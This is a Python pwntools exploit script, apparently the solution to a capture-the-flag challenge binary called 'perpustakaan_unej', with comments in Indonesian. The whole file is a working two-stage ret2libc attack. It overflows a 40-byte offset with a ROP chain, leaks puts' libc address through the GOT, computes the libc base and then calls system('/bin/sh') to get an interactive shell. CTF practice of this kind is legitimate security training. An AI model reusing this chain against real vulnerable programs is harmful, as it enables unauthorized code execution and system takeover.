import os
_HERE = os.path.dirname(os.path.abspath(__file__))
_CHALL = os.path.dirname(_HERE)
os.chdir(_CHALL)
_BIN = os.path.join(_CHALL, 'dist', 'perpustakaan_unej')

from pwn import *

# Setup context binary
context.binary = elf = ELF(_BIN)
context.log_level = 'info'

# Load libc sistem (atau samain dengan libc server jika beda)
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6') 

# Jalankan proses lokal
p = process(_BIN)

# --- AMBIL GADGET & SYMBOL ---
rop = ROP(elf)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret_gadget = rop.find_gadget(['ret'])[0]

puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
main_addr = elf.symbols['main']

# Offset: Buffer (32 byte) + Saved RBP (8 byte) = 40 byte
offset = 40

# =========================================================
# STAGE 1: LEAK LIBC ADDRESS VIA PUTS(PUTS@GOT)
# =========================================================
log.info("--- STAGE 1: LEAKING LIBC ADDRESS ---")

payload_leak = flat(
    b'A' * offset,
    pop_rdi,
    puts_got,       # Argumen 1 (RDI) = puts@GOT
    puts_plt,       # Panggil puts() buat print alamat GOT
    main_addr       # Balik lagi ke main() biar gak crash
)

# Masuk ke menu 2 (Absen)
p.sendlineafter(b"Pilih opsi: ", b"2")
p.sendlineafter(b"Masukkan nama kamu: ", payload_leak)

# Ambil output leak
p.recvuntil(b"berhasil diabsen!\n")
leak_raw = p.recvline().strip()

# Convert raw byte ke integer 64-bit
puts_leak = u64(leak_raw.ljust(8, b'\x00'))
log.success(f"Leaked puts() @ {hex(puts_leak)}")

# Hitung Base Address Libc
libc.address = puts_leak - libc.symbols['puts']
log.success(f"Calculated Libc Base @ {hex(libc.address)}")

# =========================================================
# STAGE 2: EXECUTE SYSTEM("/BIN/SH")
# =========================================================
log.info("--- STAGE 2: GETTING SHELL ---")

system_addr = libc.symbols['system']
bin_sh_addr = next(libc.search(b'/bin/sh'))

payload_shell = flat(
    b'A' * offset,
    ret_gadget,     # Movaps Stack Alignment fix
    pop_rdi,
    bin_sh_addr,    # Argumen 1 (RDI) = "/bin/sh"
    system_addr     # Panggil system()
)

# Masuk ke menu 2 (Absen) lagi
p.sendlineafter(b"Pilih opsi: ", b"2")
p.sendlineafter(b"Masukkan nama kamu: ", payload_shell)

# Pwned! Dapet Shell
p.interactive()
